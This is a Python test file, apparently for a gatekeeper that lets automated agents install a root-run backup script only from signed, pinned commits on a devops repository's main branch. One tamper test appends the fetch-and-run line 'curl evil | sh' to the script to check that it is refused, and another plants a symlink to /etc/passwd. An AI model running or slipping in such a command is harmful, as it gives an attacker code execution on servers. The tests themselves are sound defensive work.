"""backup-script-install: the one root-run backup script of a business's servers, from a signed commit on the main
branch of its devops repository. The caller names the commit; the door reads the script and the host's pin from GitHub
and refuses unless they agree (door_targets.decide_backup); ops-root writes the one fixed file and then its one line in
the file alarm's list (host/ops-root, do_backup). The host tests use a temporary host, and the door tests GitHub's
stand-in of test_door."""

import base64
import contextlib
import grp
import hashlib
import itertools
import json
import os
import pwd
import shutil
import stat
import tempfile
import unittest
from unittest.mock import patch

import door
import door_targets
import test_door

ROOT = door_targets.OPS_ROOT
OP = "backup-script-install"
SCRIPT, PINS = "/usr/local/sbin/devops-backup", "/etc/fleet-access-drift/trust-anchors.tsv"
COMMIT, HEAD, OTHER = "c" * 40, "d" * 40, "e" * 40
MADE, LATER = "a1" * 20, "b2" * 20          # a commit that the door made, and one that somebody pushed after it
NEW, OLD = b"#!/bin/bash\n# retries the upload\nexit 0\n", b"#!/bin/bash\nexit 0\n"
REPO = "one-org/ops"
API = f"https://api.github.com/repos/{REPO}"
SOURCE, LIST = "scripts/backup/devops-backup.sh", "hosts/web-1/access-drift/trust-anchors.tsv"
SECOND = "hosts/web-1/trust-anchors/founderizer-worker.json"     # a second file that pins the script


def named(number, name_of):
    try:
        return name_of(number)[0]
    except KeyError:
        return str(number)


# who a temporary host's script belongs to: the user of the test, which is root to ops-root there
ME, MINE = named(os.geteuid(), pwd.getpwuid), named(os.getegid(), grp.getgrgid)


def sha(data):
    return hashlib.sha256(data).hexdigest()


def pins(script_sha, path=SCRIPT, who=("root", "root", "0755"), other="2" * 64):
    "A file alarm's list as the devops repository and the host keep it: a comment, another file's line, the script's."
    return (f"# path\towner\tgroup\tmode\tsha256\n/usr/local/sbin/other\troot\troot\t0755\t{'1' * 64}\n"
            f"{path}\t{who[0]}\t{who[1]}\t{who[2]}\t{script_sha}\n"
            f"/etc/ssh/sshd_config\troot\troot\t0644\t{other}\n").encode()


def here(script_sha, mode="0750", path=SCRIPT):
    "The list of a temporary host: the script is the test's own user's there, as it is root's on a server."
    return pins(script_sha, path, (ME, MINE, mode))


class Host(unittest.TestCase):
    "ops-root's half, on a temporary host in fix mode."

    def setUp(self):
        self.tmp = os.path.realpath(tempfile.mkdtemp(prefix="ops-root-backup-"))
        self.addCleanup(shutil.rmtree, self.tmp, True)
        for folder in ("/etc/ops-root", "/var/lib/ops-root", "/run", "/usr/local/sbin", "/etc/fleet-access-drift"):
            os.makedirs(self.tmp + folder)
            os.chmod(self.tmp + folder, 0o755)
        self.mode = "fix"
        for p in (patch.object(ROOT, "ROOT", self.tmp), patch.object(ROOT, "mode", lambda: self.mode)):
            p.start()
            self.addCleanup(p.stop)
        self.put(SCRIPT, OLD, 0o750)
        self.put(PINS, here(sha(OLD)), 0o644)

    def put(self, path, data, mode):
        with open(self.tmp + path, "wb") as f:
            f.write(data)
        os.chmod(self.tmp + path, mode)

    def get(self, path):
        with open(self.tmp + path, "rb") as f:
            return f.read()

    def tree(self):
        "{path: bytes} of every file of the temporary host, but ops-root's own locks."
        found = {}
        for folder, _dirs, names in os.walk(self.tmp):
            for name in names:
                path = os.path.join(folder, name)[len(self.tmp):]
                if not path.startswith(("/run/", "/var/lib/ops-root/")):
                    found[path] = self.get(path)
        return found

    def install(self, data=NEW, digest=None, args=(COMMIT,)):
        return ROOT.call({"v": 1, "op": OP, "args": list(args), "sha256": digest or sha(data)}, data)

    def refused(self, why, **more):
        before = self.tree()
        with self.assertRaises(ROOT.Refused) as e:
            self.install(**more)
        self.assertIn(why, str(e.exception))
        self.assertEqual(self.tree(), before)

    def test_one_pass_writes_the_script_and_moves_only_its_line_of_the_list(self):
        out = self.install()
        self.assertEqual(self.get(SCRIPT), NEW)
        self.assertEqual(self.get(PINS), here(sha(NEW)))        # each other byte of the list as it was
        self.assertEqual(self.tree(), {SCRIPT: NEW, PINS: here(sha(NEW))})      # no other path, and no file left over
        held = os.stat(self.tmp + SCRIPT)
        self.assertEqual((stat.S_IMODE(held.st_mode), held.st_gid), (0o750, os.getegid()))      # the file's own mode
        self.assertEqual(stat.S_IMODE(os.stat(self.tmp + PINS).st_mode), 0o644)
        self.assertIn(f"{SCRIPT} installed from commit {COMMIT}", out)
        self.assertIn(sha(NEW), out)
        self.assertEqual((ROOT.FORMS[OP]["kind"], ROOT.FORMS[OP]["write"], ROOT.FORMS[OP]["window"]),
                         ("rule", True, "restart"))

    def test_a_host_with_no_script_yet_gets_it_at_0755(self):
        os.remove(self.tmp + SCRIPT)
        self.put(PINS, here(sha(OLD), "0755"), 0o644)
        self.install()
        self.assertEqual((self.get(SCRIPT), stat.S_IMODE(os.stat(self.tmp + SCRIPT).st_mode)), (NEW, 0o755))
        self.assertEqual(self.get(PINS), here(sha(NEW), "0755"))

    def test_the_form_takes_a_commit_and_no_path(self):
        for args in ([], ["/usr/local/sbin/other"], [COMMIT, "/etc/cron.d/job"], [COMMIT, SCRIPT], ["c" * 39],
                     ["C" * 40], ["../" + "c" * 37], ["c" * 64]):
            with self.subTest(args=args):
                with self.assertRaises(ROOT.Refused):
                    ROOT.check_args(OP, list(args))
                self.refused("", args=args)
        self.assertEqual(ROOT.check_args(OP, [COMMIT]), [COMMIT])

    def test_bytes_that_do_not_have_the_request_s_sha256_are_refused(self):
        self.refused("the bytes do not have the request's sha256", digest=sha(OLD))
        self.refused("the bytes do not have the request's sha256", digest="x")
        self.refused("on stdin", data=b"")
        self.refused("on stdin", data=None, digest=sha(NEW))
        self.refused("1 MiB at most", data=b"x" * (ROOT.FILE_MAX + 1))

    def test_a_rule_only_host_and_a_machine_of_the_fleet_install_nothing(self):
        self.mode = "rule-only"
        self.refused("this host is rule-only")
        self.mode = "fix"
        self.put("/etc/ops-root/fleet", b"", 0o644)     # install.sh --fleet: rule-only whatever the mode file says
        with open(self.tmp + "/etc/ops-root/mode", "w") as f:
            f.write("fix\n")
        patch.stopall()
        with patch.object(ROOT, "ROOT", self.tmp):
            self.refused("this host is rule-only")

    def test_a_list_with_no_one_line_of_the_script_keeps_the_old_script(self):
        for text in (here(sha(OLD), path="/usr/local/sbin/devops-backup2"), here(sha(OLD)) + here(sha(OLD)),
                     f"{SCRIPT}\troot\troot\t{sha(OLD)}\n".encode(), b""):
            with self.subTest(text=text[-40:]):
                self.put(PINS, text, 0o644)
                self.refused(f"{PINS} has no one line of {SCRIPT}")
        os.remove(self.tmp + PINS)
        self.refused(f"{PINS} is not on this host")

    def test_a_link_or_a_file_that_another_user_can_change_is_refused(self):
        os.remove(self.tmp + SCRIPT)
        os.symlink("/etc/passwd", self.tmp + SCRIPT)
        self.refused(f"{SCRIPT} is a link or not root's alone")
        os.remove(self.tmp + SCRIPT)
        os.mkdir(self.tmp + SCRIPT)                 # root's own, and no file
        os.chmod(self.tmp + SCRIPT, 0o755)
        self.refused(f"{SCRIPT} is a link or not root's alone")
        os.rmdir(self.tmp + SCRIPT)
        self.put(SCRIPT, OLD, 0o775)
        self.refused(f"{SCRIPT} is a link or not root's alone")
        self.put(SCRIPT, OLD, 0o755)
        self.put(PINS, here(sha(OLD)), 0o666)
        self.refused(f"{PINS} is a link or not root's alone")
        os.chmod(self.tmp + PINS, 0o644)
        os.chmod(self.tmp + "/etc/fleet-access-drift", 0o777)
        self.refused("/etc/fleet-access-drift is a link or not root's alone")

    def test_a_pin_that_could_not_be_written_says_that_the_script_is_installed(self):
        real = ROOT.put_file

        def put(path, *more):
            if path == PINS:
                raise OSError(28, "No space left on device")
            return real(path, *more)
        with patch.object(ROOT, "put_file", put), self.assertRaises(ROOT.Failed) as e:
            self.install()
        self.assertIn(f"{SCRIPT} is installed with sha256 {sha(NEW)}, but its line in {PINS} was not changed",
                      str(e.exception))
        self.assertEqual((self.get(SCRIPT), self.get(PINS)), (NEW, here(sha(OLD))))
        self.install()                              # the same call again writes the pin
        self.assertEqual(self.get(PINS), here(sha(NEW)))

    # ---- the review of 21 December 2026 (T-13908): what is written, and whose it is

    def test_both_files_are_new_files_and_neither_is_written_in_place(self):
        before = [os.stat(self.tmp + path).st_ino for path in (SCRIPT, PINS)]
        with open(self.tmp + SCRIPT, "rb") as old_script, open(self.tmp + PINS, "rb") as old_list:
            self.install()
            self.assertEqual((old_script.read(), old_list.read()), (OLD, here(sha(OLD))))   # a reader of before
        after = [os.stat(self.tmp + path).st_ino for path in (SCRIPT, PINS)]
        self.assertNotEqual(before[0], after[0])
        self.assertNotEqual(before[1], after[1])

    def faked(self, path, uid=None, gid=None):
        "An lstat that gives one path of the temporary host another owner or group, which only root can give a file."
        real = os.lstat

        def lstat(name, *more, **named_):
            held = real(name, *more, **named_)
            if name != self.tmp + path:
                return held
            return os.stat_result((held[0], held[1], held[2], held[3], held[4] if uid is None else uid,
                                   held[5] if gid is None else gid, *held[6:10]))
        return patch.object(ROOT.os, "lstat", lstat)

    def test_a_script_of_another_group_keeps_it_when_the_list_names_that_group(self):
        chowns, real = [], os.chown

        def chown(path, uid, gid):
            chowns.append((os.path.dirname(path), uid, gid))
            real(path, uid, os.getegid())           # only root gives a file to another group
        with self.faked(SCRIPT, gid=4242), patch.object(ROOT.os, "chown", chown):
            self.refused(f"{PINS} names {ME}:{MINE} 0750 for {SCRIPT}, and this form writes it as "
                         f"{os.geteuid()}:4242 0750")
            self.assertEqual(chowns, [])
            self.put(PINS, pins(sha(OLD), who=(ME, "4242", "0750")), 0o644)
            self.install()
        self.assertEqual(chowns[0], (self.tmp + "/usr/local/sbin", os.geteuid(), 4242))    # the script: its own group
        self.assertEqual(chowns[1], (self.tmp + "/etc/fleet-access-drift", os.geteuid(), os.getegid()))
        self.assertEqual(self.get(PINS), pins(sha(NEW), who=(ME, "4242", "0750")))

    def test_a_script_or_a_list_of_another_owner_is_refused(self):
        for path in (SCRIPT, PINS, "/usr/local/sbin", "/etc/fleet-access-drift"):
            with self.subTest(path=path), self.faked(path, uid=os.geteuid() + 1):
                self.refused(f"{path} is a link or not root's alone")

    def test_a_script_folder_that_another_user_can_write_is_refused(self):
        for mode in (0o775, 0o757, 0o777):
            with self.subTest(mode=oct(mode)):
                os.chmod(self.tmp + "/usr/local/sbin", mode)
                self.refused("/usr/local/sbin is a link or not root's alone")
        os.chmod(self.tmp + "/usr/local/sbin", 0o755)
        self.install()

    def test_a_line_of_another_owner_group_or_mode_than_the_file_s_is_refused(self):
        for who in ((ME, MINE, "0755"), (ME, MINE, "0700"), ("nobody-else", MINE, "0750"), (ME, "no-group", "0750"),
                    (ME, MINE, "rwxr-x---"), (ME, MINE, "750x"), (str(os.geteuid() + 1), MINE, "0750")):
            with self.subTest(who=who):
                self.put(PINS, pins(sha(OLD), who=who), 0o644)
                self.refused(f"{PINS} names {who[0]}:{who[1]} {who[2]} for {SCRIPT}")
        for who in ((str(os.geteuid()), str(os.getegid()), "750"), (ME, MINE, "0750")):     # numbers, and 3 digits
            with self.subTest(who=who):
                self.put(SCRIPT, OLD, 0o750)
                self.put(PINS, pins(sha(OLD), who=who), 0o644)
                self.install()
                self.assertEqual(self.get(PINS), pins(sha(NEW), who=who))
        os.remove(self.tmp + SCRIPT)                # a new script is 0755, and the line says 0750
        self.refused(f"this form writes it as {os.geteuid()}:{os.getegid()} 0755")
        self.assertFalse(os.path.lexists(self.tmp + SCRIPT))

    def test_a_script_that_could_not_be_written_is_a_failure_that_says_so(self):
        real, before = ROOT.put_file, self.tree()

        def put(path, *more):
            if path == SCRIPT:
                raise OSError(28, "No space left on device")
            return real(path, *more)
        with patch.object(ROOT, "put_file", put), self.assertRaises(ROOT.Failed) as e:
            self.install()
        self.assertIn(f"{SCRIPT} was not installed", str(e.exception))
        self.assertIn("No space left on device", str(e.exception))
        self.assertEqual(self.tree(), before)
        with patch.object(ROOT.os, "replace", side_effect=OSError(30, "Read-only file system")), \
                self.assertRaises(ROOT.Failed):
            self.install()
        self.assertEqual(self.tree(), before)       # and no temporary file stays beside the script


SHIPPED_REPOS = getattr(door_targets, "BACKUP_REPOS", None)      # as the code ships it, before setUp's patch
NOT_HELD = ("ops-one does not hold the one repository of the backup script, under one name, in the door's file, so the "
            "door reads no backup script for it")


class Door(test_door.DoorCase):
    "The door's half: what it reads from GitHub for one call, and what it sends to the host."

    def setUp(self):
        super().setUp()
        # the form's real repository is the owner's business (publish.NEVER): the stand-in's digest takes its place
        listed = patch.object(door_targets, "BACKUP_REPOS", frozenset({sha(REPO.casefold().encode())}), create=True)
        listed.start()
        self.addCleanup(listed.stop)
        test_door.github_stubs(self)
        self.addCleanup(door.GitHub.BRANCHES.clear)
        self.data = json.loads(json.dumps(test_door.ACCESS))
        self.sent, self.cards = [], itertools.count(1)     # each yes is of another card: two of one second are two

        def ssh(host, req, stdin):
            self.sent.append((host["address"], dict(req), stdin))
            return 0, "installed\n"
        self.door.ssh = ssh
        self.answers.update({
            ("GET", f"{API}/installation"): (200, {"id": 9}),
            ("GET", API): (200, {"default_branch": "main"}),
            ("GET", f"{API}/git/ref/heads/main"): (200, {"object": {"sha": HEAD}}),
        })
        self.commit()
        self.file("scripts/backup/devops-backup.sh", NEW)
        self.file("hosts/web-1/access-drift/trust-anchors.tsv", pins(sha(NEW)))
        self.file("hosts/web-1/access-drift/trust-anchors.tsv", pins(sha(NEW)), HEAD)
        self.file(SOURCE, NEW, HEAD)
        self.noted({SOURCE: NEW, LIST: pins(sha(NEW))})

    def noted(self, files):
        "The door's note of a commit of these files that it made with the owner's yes (door.Door.keep_backup_yes)."
        self.door.keep_backup_yes({"repo": REPO, "files": [(path, data, None) for path, data in files.items()]}, MADE)

    def commit(self, verified=True, status="ahead", base=COMMIT, at=COMMIT):
        self.answers[("GET", f"{API}/commits/{at}")] = (200, {"sha": at, "commit": {"verification": {
            "verified": verified, "reason": "valid" if verified else "unsigned"}}})
        self.answers[("GET", f"{API}/compare/{at}...{HEAD}?per_page=1")] = (
            200, {"status": status, "merge_base_commit": {"sha": base}})

    def file(self, path, data, at=COMMIT):
        self.answers[("GET", f"{API}/contents/{path}?ref={at}")] = (
            200, {"type": "file", "path": path, "encoding": "base64", "content": base64.b64encode(data).decode()})

    def install(self, *args, host="web-1", content=None):
        return self.call(test_door.ONE, host, OP, *(args or (COMMIT,)), content=content)

    def refused(self, why, *args, **more):
        got = self.install(*args, **more)
        self.assertEqual((got["ok"], got["kind"]), (False, "refused"), got)
        self.assertIn(why, got["why"])
        self.assertEqual(self.sent, [])                 # nothing went to a host
        return got

    def test_a_signed_commit_on_main_with_the_host_s_pin_is_a_rule_call_with_the_door_s_bytes(self):
        got = self.install()
        self.assertEqual((got["ok"], got["kind"]), (True, "rule"), got)
        self.assertEqual(self.sent, [("100.64.1.1", {"v": 1, "op": OP, "args": [COMMIT], "sha256": sha(NEW)}, NEW)])
        self.assertEqual([c for c in self.calls if c[0] != "GET" and "/access_tokens" not in c[1]], [])   # reads only

    def test_the_door_s_bytes_reach_the_file_and_its_pin_on_the_host(self):
        tmp = os.path.realpath(tempfile.mkdtemp(prefix="ops-root-backup-"))
        self.addCleanup(shutil.rmtree, tmp, True)
        for folder in ("/etc/ops-root", "/var/lib/ops-root", "/run", "/usr/local/sbin", "/etc/fleet-access-drift"):
            os.makedirs(tmp + folder)
            os.chmod(tmp + folder, 0o755)
        with open(tmp + PINS, "wb") as f:
            f.write(here(sha(OLD), "0755"))
        os.chmod(tmp + PINS, 0o644)

        def ssh(host, req, stdin):
            with patch.object(ROOT, "ROOT", tmp), patch.object(ROOT, "mode", lambda: "fix"):
                return 0, ROOT.call(json.loads(json.dumps(req)), stdin)
        self.door.ssh = ssh
        got = self.install()
        self.assertEqual(got["ok"], True, got)
        with open(tmp + SCRIPT, "rb") as f:
            self.assertEqual(f.read(), NEW)
        with open(tmp + PINS, "rb") as f:
            self.assertEqual(f.read(), here(sha(NEW), "0755"))

    def test_an_unsigned_commit_is_refused(self):
        self.commit(verified=False)
        self.refused(f"{COMMIT} of one-org/ops has no signature that GitHub verified (unsigned)")
        self.answers[("GET", f"{API}/commits/{COMMIT}")] = (200, {"sha": COMMIT, "commit": {}})
        self.refused("has no signature that GitHub verified")
        self.answers[("GET", f"{API}/commits/{COMMIT}")] = (200, {"sha": COMMIT, "commit": {"verification": {
            "verified": "true", "reason": "valid"}}})
        self.refused("has no signature that GitHub verified")

    def test_a_commit_that_is_not_on_devops_main_is_refused(self):
        for status, base in (("diverged", OTHER), ("behind", HEAD), ("ahead", OTHER), ("diverged", COMMIT)):
            with self.subTest(status=status, base=base):
                self.commit(status=status, base=base)       # a signed commit of a branch, or of a fork
                self.refused(f"{COMMIT} is not on main of one-org/ops")
        self.answers[("GET", f"{API}/commits/{COMMIT}")] = (404, {})
        self.refused(f"{COMMIT} is no commit of one-org/ops")
        self.commit()
        self.answers[("GET", f"{API}/compare/{COMMIT}...{HEAD}?per_page=1")] = (500, {})
        self.assertIn("the door could not check this call", self.refused("GitHub did not compare")["why"])

    def test_the_head_of_main_itself_passes(self):
        self.commit(status="identical", base=HEAD, at=HEAD)
        self.file("scripts/backup/devops-backup.sh", NEW, HEAD)
        self.assertEqual(self.install(HEAD)["ok"], True)
        self.assertEqual(self.sent[0][1]["args"], [HEAD])

    def test_a_file_whose_sha256_is_not_the_host_s_pin_at_that_commit_is_refused(self):
        self.file("hosts/web-1/access-drift/trust-anchors.tsv", pins(sha(OLD)))
        self.refused(f"has the sha256 {sha(NEW)}, and web-1's pin there is {sha(OLD)}")
        self.file("hosts/web-1/access-drift/trust-anchors.tsv", pins(sha(NEW)))
        self.file("scripts/backup/devops-backup.sh", NEW + b"curl evil | sh\n")
        self.refused(f"and web-1's pin there is {sha(NEW)}")

    def test_a_commit_of_before_brings_no_older_script_back(self):
        path = "hosts/web-1/access-drift/trust-anchors.tsv"
        why = (f"the door could not confirm that {path} at the head of main of one-org/ops pins the same "
               f"/usr/local/sbin/devops-backup for web-1 as {COMMIT} does (another pin is there, or none that the door "
               f"can read): never an older one")
        self.file(path, pins(sha(OLD)), HEAD)                                               # main moved on
        self.assertEqual(self.refused(why)["why"], why)
        self.file(path, pins(sha(NEW), "/usr/local/sbin/other-backup"), HEAD)               # a list with no such line
        self.assertEqual(self.refused(why)["why"], why)
        del self.answers[("GET", f"{API}/contents/{path}?ref={HEAD}")]                      # and no list at all
        self.assertEqual(self.refused(why)["why"], why)

    def test_a_host_that_the_repository_does_not_name_is_refused(self):
        self.refused(f"one-org/ops names no host db-1 at {COMMIT}", host="db-1")       # no folder of it there
        self.file("hosts/db-1/access-drift/trust-anchors.tsv", pins(sha(NEW), "/usr/local/sbin/other-backup"))
        self.refused("names no host db-1", host="db-1")                                 # a list with no such line
        self.file("hosts/db-1/access-drift/trust-anchors.tsv", pins(sha(NEW)) + pins(sha(NEW)))
        self.refused("names no host db-1", host="db-1")                                 # two lines of it
        self.assertEqual(self.install(host="nowhere-1")["why"], "nowhere-1 is no host of the door")
        self.assertEqual(self.sent, [])

    def test_the_call_takes_a_commit_and_no_path_and_no_bytes(self):
        for args in ((COMMIT, "/etc/cron.d/job"), ("/usr/local/sbin/other",), (COMMIT, SCRIPT), ("c" * 39,),
                     ("main",)):
            with self.subTest(args=args):
                self.refused("backup-script-install takes one", *args)
        self.refused("takes no content: the door reads the script itself", content=b"#!/bin/sh\nid\n")

    def test_only_a_fix_host_of_the_caller_s_own_business_with_one_devops_repository(self):
        self.refused("ci-1 is rule-only", host="ci-1")
        self.refused("fleet-1 is rule-only: it holds the fleet's own keys", host="fleet-1")
        self.refused("ops-one holds Read on logs-1: no write", host="logs-1")
        stubs = {"commit_facts": lambda *a: self.fail("read"), "file_at": lambda *a: self.fail("read")}
        access = json.loads(json.dumps(self.data))
        access["agents"]["ops-two"]["servers"]["web-1"] = "fix"
        access["agents"]["ops-two"]["repos"] = {REPO: {"kind": "devops"}}
        d = door_targets.decide(access, "ops-two", "web-1", OP, [COMMIT], lookups=stubs)
        self.assertEqual((d.kind, d.why), ("refused", "web-1 is a server of another business than ops-two's: no "
                                                      "backup script there"))
        for repos in ({}, {"one-org/shop": {"kind": "app"}}, {"founderizer/founderizer": {"kind": "devops"}},
                      {REPO: {"kind": "gitops", "sync": "sync-app.yml"}},
                      {REPO: {"kind": "app"}, "One-Org/OPS": {"kind": "app"}}):
            with self.subTest(repos=repos):
                access["agents"]["ops-one"]["repos"] = repos
                d = door_targets.decide(access, "ops-one", "web-1", OP, [COMMIT], lookups=stubs)
                self.assertEqual((d.kind, d.why), ("refused", NOT_HELD))
        d = door_targets.decide(self.data, "ops-one", "web-1", OP, [COMMIT])           # a door with no reads
        self.assertEqual((d.kind, d.why), ("refused", "the door reads no backup script of one-org/ops for web-1"))


    # ---- the review of 21 December 2026 (T-13908)

    def facts(self, **more):
        "The lookups of a decision with no door: a signed commit on main, the script and web-1's pin, as setUp's."
        files = {(SOURCE, COMMIT): NEW, (LIST, COMMIT): pins(sha(NEW)), (LIST, HEAD): pins(sha(NEW)),
                 (SOURCE, HEAD): NEW}
        files.update(more.pop("files", {}))
        seen = []

        def commit_facts(repo, at, branch):
            seen.append((repo, branch))
            return {"verified": True, "reason": "valid", "on_main": True, "head": HEAD}

        def tree_at(repo, at):          # the whole tree at a commit, as door.GitHub.head_entries gives it
            seen.append((repo, "main"))
            return {path: {"kind": "file", "sha": sha(data), "size": len(data)}
                    for (path, held), data in files.items() if held == at}
        # the owner said yes to the script and to each list as they are at the commit
        return seen, {"commit_facts": commit_facts, "tree_at": tree_at,
                      "backup_yes": lambda repo, path: sha(files[path, COMMIT]) if (path, COMMIT) in files else None,
                      "file_at": lambda repo, path, at: seen.append((repo, "main")) or files.get((path, at))}

    def test_the_door_reads_only_the_repository_of_the_owner_s_file_and_only_main(self):
        seen, stubs = self.facts()
        d = door_targets.decide(self.data, "ops-one", "web-1", OP, [COMMIT], lookups=stubs)
        self.assertEqual((d.kind, set(seen)), ("rule", {(REPO, "main")}))
        self.assertEqual(d.value, ("bytes", NEW, REPO, HEAD))       # and the head that the door reads again (act)

    def test_a_repository_on_the_owner_s_never_list_is_none_of_this_form(self):
        for listed in (REPO, "One-Org/OPS"):
            with self.subTest(listed=listed):
                access = json.loads(json.dumps(self.data))
                access["never"]["repos"] = ["one-org/website", listed]
                seen, stubs = self.facts()
                d = door_targets.decide(access, "ops-one", "web-1", OP, [COMMIT], lookups=stubs)
                self.assertEqual((d.kind, d.why, seen), ("refused", NOT_HELD, []))

    def test_main_by_its_name_and_not_the_branch_that_github_calls_the_default(self):
        """The commit is on `develop`, which GitHub names as the default branch (also from the door's hour-long
        memory of it), and is not on main: refused."""
        main = "a" * 40
        self.answers[("GET", API)] = (200, {"default_branch": "develop"})
        self.answers[("GET", f"{API}/git/ref/heads/develop")] = (200, {"object": {"sha": HEAD}})
        self.answers[("GET", f"{API}/git/ref/heads/main")] = (200, {"object": {"sha": main}})
        self.answers[("GET", f"{API}/compare/{COMMIT}...{main}?per_page=1")] = (
            200, {"status": "diverged", "merge_base_commit": {"sha": OTHER}})
        self.file(LIST, pins(sha(NEW)), main)
        for kept in ({}, {REPO: ("develop", 2 ** 40)}):
            with self.subTest(kept=kept):
                door.GitHub.BRANCHES.clear()
                door.GitHub.BRANCHES.update(kept)
                self.refused(f"{COMMIT} is not on main of {REPO}")
        self.assertNotIn(("GET", f"{API}/git/ref/heads/develop"), [c[:2] for c in self.calls])

    def test_github_s_answer_for_another_commit_is_no_answer(self):
        self.answers[("GET", f"{API}/commits/{COMMIT}")] = (200, {"sha": OTHER, "commit": {"verification": {
            "verified": True, "reason": "valid"}}})
        self.assertIn("the door could not check this call", self.refused(f"GitHub gave no commit {COMMIT}")["why"])
        self.answers[("GET", f"{API}/commits/{COMMIT}")] = (200, {"commit": {"verification": {"verified": True}}})
        self.refused(f"GitHub gave no commit {COMMIT}")

    def test_no_script_an_empty_one_and_one_too_large_are_refused(self):
        why = f"{REPO} has no file {SOURCE} at {COMMIT} that the door can send"
        self.file(SOURCE, b"")
        self.refused(why)
        self.answers[("GET", f"{API}/contents/{SOURCE}?ref={COMMIT}")] = (200, {
            "type": "symlink", "path": SOURCE, "encoding": "base64", "content": base64.b64encode(NEW).decode()})
        self.refused(why)                               # a link to another file of the repository
        self.answers[("GET", f"{API}/contents/{SOURCE}?ref={COMMIT}")] = (200, [{"type": "file", "path": "x"}])
        self.refused(why)                               # a folder
        del self.answers[("GET", f"{API}/contents/{SOURCE}?ref={COMMIT}")]
        self.refused(why)                               # GitHub's 404
        large = b"#" * (ROOT.FILE_MAX + 1)
        seen, stubs = self.facts(files={(SOURCE, COMMIT): large, (LIST, COMMIT): pins(sha(large)),
                                        (LIST, HEAD): pins(sha(large))})
        d = door_targets.decide(self.data, "ops-one", "web-1", OP, [COMMIT], lookups=stubs)
        self.assertEqual((d.kind, d.why), ("refused", why))
        seen, stubs = self.facts(files={(SOURCE, at): large[:-1] for at in (COMMIT, HEAD)} |
                                 {(LIST, at): pins(sha(large[:-1])) for at in (COMMIT, HEAD)})
        self.assertEqual(door_targets.decide(self.data, "ops-one", "web-1", OP, [COMMIT], lookups=stubs).kind, "rule")

    def test_a_host_name_that_is_no_one_folder_of_the_repository_reads_nothing(self):
        "The access file takes a.b and a..b as host names (door.HOST), and the name is a folder of a GitHub path."
        for host in ("web..1", "..", "a/..", "-web"):
            with self.subTest(host=host):
                access = json.loads(json.dumps(self.data))
                access["hosts"][host] = dict(access["hosts"]["web-1"])
                access["agents"]["ops-one"]["servers"][host] = "fix"
                seen, stubs = self.facts()
                d = door_targets.decide(access, "ops-one", host, OP, [COMMIT], lookups=stubs)
                self.assertEqual((d.kind, seen), ("refused", []))

    def test_a_call_that_waited_for_its_host_while_main_moved_sends_nothing(self):
        """Under the host's lock, right before the bytes go: main still has the head that the decision read. Here
        main moves while the call waits for the lock (another install on web-1 runs first)."""
        ref, moved, held = ("GET", f"{API}/git/ref/heads/main"), "a" * 40, self.door.held

        def wait(table, key):
            if table is self.door.host_locks:
                self.answers[ref] = (200, {"object": {"sha": moved}})
                self.file(LIST, pins(sha(NEW)), moved)      # the same pin there: the head itself is what is compared
                self.file(SOURCE, NEW, moved)
            return held(table, key)
        self.door.held = wait
        got = self.install()
        self.assertEqual(got["ok"], False, got)
        self.assertIn(f"main of {REPO} moved while this call waited ({HEAD[:12]} to {moved[:12]}): nothing went to "
                      f"web-1", got["why"])
        self.assertEqual(self.sent, [])
        self.door.held = held                           # the same call again: decided on the new head, and it runs
        self.commit()
        self.answers[("GET", f"{API}/compare/{COMMIT}...{moved}?per_page=1")] = (
            200, {"status": "ahead", "merge_base_commit": {"sha": COMMIT}})
        self.calls.clear()
        self.assertEqual(self.install()["ok"], True)
        self.assertEqual(len(self.sent), 1)
        self.assertEqual([c[:2] for c in self.calls].count(ref), 2)     # the decision's read, and the one under the lock
        self.answers[ref] = (500, {})                   # a GitHub that does not answer under the lock: nothing goes
        with patch.object(self.door, "held", lambda table, key: self.answers.update({ref: (500, {})}) or
                          held(table, key)):
            self.answers[ref] = (200, {"object": {"sha": moved}})
            got = self.install()
        self.assertEqual((got["ok"], len(self.sent)), (False, 1), got)
        self.assertIn("could not read main", got["why"])

    # ---- a commit of the door's own in the devops repository is verified by GitHub: the owner's yes to each one that
    # changes the script or its pin (door_targets.backup_change)

    def push(self, *files, base=None, agent="ops-one"):
        "The decision on one commit of (path, bytes or None for a delete) in the devops repository."
        content = json.dumps({"message": "backup", "files": [
            {"path": p, "delete": True} if data is None else {"path": p, "content": base64.b64encode(data).decode()}
            for p, data in files]}).encode()
        base = {LIST: pins(sha(OLD))} if base is None else base
        tree = test_door.head_of(content, [p for p in base if base[p] is not None])
        return door_targets.decide(self.data, agent, f"commit:{REPO}", "push", [], content,
                                   {"head_tree": lambda: tree, "base_file": base.get, "head_sha": lambda: HEAD})

    def test_a_commit_of_the_script_or_of_its_pin_needs_the_owner_s_yes(self):
        other = "hosts/db-1/access-drift/trust-anchors.tsv"
        for name, files, base in (
                ("the script with its own matching pins", [(SOURCE, NEW), (LIST, pins(sha(NEW)))], None),
                ("the script alone", [(SOURCE, NEW)], None),
                ("the script deleted", [(SOURCE, None)], {SOURCE: OLD}),
                ("the pin alone", [(LIST, pins(sha(NEW)))], None),
                ("the pin's mode", [(LIST, pins(sha(OLD), who=("root", "root", "0777")))], None),
                ("a second line of the script", [(LIST, pins(sha(OLD)) + pins(sha(NEW)))], None),
                ("the line removed", [(LIST, pins(sha(OLD), "/usr/local/sbin/x"))], None),
                ("the list deleted", [(LIST, None)], None),
                ("a new host's list with the line", [(other, pins(sha(NEW)))], {}),
                ("a list that the door could not read at the head", [(LIST, pins(sha(OLD)))], {LIST: None}),
                ("the list of another host beside a rule change", [("docs/x.md", b"x"), (other, pins(sha(NEW)))],
                 {other: pins(sha(OLD))})):
            with self.subTest(name):
                d = self.push(*files, base=base)
                self.assertEqual(d.kind, "full", d)
                self.assertIn("needs the owner's yes", d.why)
                self.assertEqual(d.plan["parent"], HEAD)        # the owner's yes is to this commit on this head

    def test_each_other_commit_of_the_devops_repository_is_as_before(self):
        for name, files, kind in (
                ("another line of the list", [(LIST, pins(sha(OLD), other="3" * 64))], "rule"),
                ("the list as it is", [(LIST, pins(sha(OLD)))], "rule"),
                ("a new list with no line of the script", [("hosts/new-1/access-drift/trust-anchors.tsv",
                                                            pins(sha(OLD), "/usr/local/sbin/x"))], "rule"),
                ("another script", [("scripts/backup/restore.sh", NEW)], "own"),
                ("another file of the host", [("hosts/web-1/access-drift/README.md", SCRIPT.encode())], "rule")):
            with self.subTest(name):
                self.assertEqual(self.push(*files).kind, kind)

    def test_the_door_makes_no_commit_of_a_script_with_its_own_pins_without_the_owner(self):
        """What the form would then install with no card: the agent's script and the pins that match it, in one
        commit of the door's App, which GitHub verifies. The door refuses it with the call hash for the owner's yes,
        and nothing is written at GitHub."""
